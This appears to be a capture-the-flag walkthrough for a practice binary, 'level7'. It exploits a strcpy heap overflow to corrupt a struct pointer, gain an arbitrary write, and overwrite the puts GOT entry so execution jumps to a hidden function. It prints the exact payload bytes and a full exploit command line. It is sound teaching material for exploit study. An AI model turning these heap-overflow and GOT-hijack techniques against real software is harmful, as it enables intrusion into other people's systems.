# Intro

This guide describes the process used to exploit a heap-based buffer overflow vulnerability in the `level7` executable. The vulnerability allows corruption of heap metadata and adjacent structures due to unsafe usage of `strcpy()` on undersized heap allocations.

The objective is to overwrite a Global Offset Table (GOT) entry so execution flow is redirected into the hidden function `m`, ultimately achieving arbitrary code execution.

# Exploit

The `level7` binary contains a heap overflow vulnerability caused by copying user-controlled data into fixed-size heap buffers using `strcpy()`.

Because the copy operation performs no bounds checking, it becomes possible to:

- overflow adjacent heap structures
- overwrite internal pointers
- gain an arbitrary write primitive
- hijack execution flow through GOT overwriting

---

# Type of Exploit

## Heap Buffer Overflow

The vulnerability originates from dynamically allocated heap buffers that are too small for the copied input.

The program allocates fixed 8-byte chunks and then copies attacker-controlled data into them using:

```c
strcpy(buffer, argv[1]);
```

Since `strcpy()` only stops at a null terminator (`\x00`) and performs no length validation, data larger than the allocated buffer spills into adjacent heap memory.

This allows corruption of nearby heap structures.

---

## Arbitrary Write Primitive

Two heap structures are allocated sequentially.

The second structure contains:

- an integer ID
- a pointer to another buffer

By overflowing the first heap buffer, the pointer inside the second structure can be overwritten.

When the program later executes another `strcpy()` using `argv[2]`, the write destination becomes attacker-controlled.

This creates a classic:

```text
Write-What-Where Primitive
```

Where:

- attacker controls WHAT is written
- attacker controls WHERE it is written

---

## GOT Hijacking

Dynamically linked binaries use the Global Offset Table (GOT) to resolve function addresses at runtime.

The GOT is writable.

Using the arbitrary write primitive, the exploit overwrites the GOT entry for `puts()` with the address of the hidden function `m`.

After corruption:

```text
puts() → m()
```

Any later call to `puts()` redirects execution into the target function.

# Step by step

## Step 0 – Execute the Binary with Random Input

The binary should first be tested with normal arguments to observe behavior.

Example:

```bash
./level7 AAAA BBBB
```

The program executes normally without crashing.

---

## Step 1 – Identify the Heap Overflow

The vulnerability exists because the program allocates small heap buffers and copies user input without bounds checking.

Example vulnerable code:

```c
char *buffer = malloc(8);
strcpy(buffer, argv[1]);
```

Because the allocation is only 8 bytes, any larger input overflows into adjacent heap memory.

---

## Step 2 – Analyze Heap Layout

The binary allocates two structures sequentially on the heap.

### Structure Layout

```text
[ Buffer 1 ][ Struct 2 ]
```

The second structure contains:

```text
[ ID ][ Pointer ]
```

By overflowing Buffer 1, the pointer inside Struct 2 becomes controllable.

This is the critical primitive used for exploitation.

---

## Step 3 – Identify Target Function and GOT Entry

### Target Function (`m`)

The hidden function is located at:

```text
0x080484f4
```

This function acts as the "win" function.

---

### GOT Entry (`puts@got.plt`)

The GOT entry to overwrite is:

```text
0x08049928
```

This is the runtime-resolved address for `puts()`.

---

## Step 4 – Build Arbitrary Write Primitive

The exploit works in two stages:

### Stage 1 – Overflow Heap Buffer

`argv[1]` overflows Buffer 1 and overwrites the pointer in Struct 2.

Payload:

```text
00001111222233334444\x28\x99\x04\x08
```

### Payload Breakdown

| Component | Purpose |
|---|---|
| `00001111222233334444` | Padding to reach adjacent structure |
| `\x28\x99\x04\x08` | Address of `puts@got.plt` |

After the overflow:

```text
Struct2->pointer = 0x08049928
```

---

### Stage 2 – Arbitrary Write

The program later executes:

```c
strcpy(struct2->pointer, argv[2]);
```

Because the pointer was corrupted, `argv[2]` is written directly into the GOT entry.

Payload:

```text
\xf4\x84\x04\x08
```

This is the address of function `m`.

---

## Step 5 – Final Payload

### `argv[1]`

```text
00001111222233334444\x28\x99\x04\x08
```

### `argv[2]`

```text
\xf4\x84\x04\x08
```

Final exploit command:

```bash
./level7 $(python -c 'print "00001111222233334444" + "\x28\x99\x04\x08"') $(python -c 'print "\xf4\x84\x04\x08"')
```

---

## Step 6 – Exploit Execution Flow

After execution:

1. Buffer 1 overflows successfully
2. Pointer in Struct 2 is overwritten
3. `argv[2]` overwrites `puts@got.plt`
4. GOT entry for `puts()` now points to `m`
5. Program later calls `puts()`
6. Execution redirects into `m`

---

## Step 7 – Analyze Segmentation Fault

Although the exploit successfully hijacks the GOT, the binary crashes before reaching the hijacked `puts()` call.

### Crash Location

```text
fgets()
```

### Cause

The program attempts to open a file using:

```c
fopen(...)
```

However, the expected file does not exist.

As a result:

```text
fopen() returns NULL
```

The program fails to validate the return value and passes the NULL pointer directly into:

```c
fgets()
```

This causes a segmentation fault before the hijacked `puts()` executes.

---

## Step 8 – Identify Required File

Run GDB and inspect the string passed into `fopen()`.

Example:

```bash
gdb ./level7
```

Then inspect:

```gdb
x/s 0x080486eb
```

This reveals the required file path.

---

## Step 9 – Create Dummy File

Create the missing file so `fopen()` succeeds.

Example:

```bash
echo "dummy" > /path/to/expected/file
```

This prevents the NULL pointer dereference.

---

## Step 10 – Execute Final Exploit

Run the exploit again:

```bash
./level7 $(python -c 'print "00001111222233334444" + "\x28\x99\x04\x08"') $(python -c 'print "\xf4\x84\x04\x08"')
```

Now:

- `fopen()` succeeds
- `fgets()` completes safely
- the program reaches `puts()`
- execution jumps into `m`

---

# Exploit Status Report

| Exploit Stage | Status | Verification |
|---|---|---|
| Overflow Buffer 1 | Success | Padding correctly reached target pointer |
| Overwrite Pointer 2 | Success | Struct 2 pointer changed to `0x08049928` |
| GOT Hijack | Success | `puts@got.plt` overwritten with `0x080484f4` |
| Trigger Function `m` | Success (after remediation) | Execution redirected successfully |

---

# Summary of Results

The heap overflow successfully corrupts the adjacent structure pointer.

The arbitrary write primitive allows direct modification of the GOT.

The `puts()` GOT entry is overwritten with the address of function `m`.

Once environmental dependencies are satisfied, execution flow redirects into the hidden function, achieving arbitrary code execution.

The exploit demonstrates:

- heap buffer overflow exploitation
- arbitrary write primitives
- GOT hijacking
- control flow redirection through dynamic linking abuse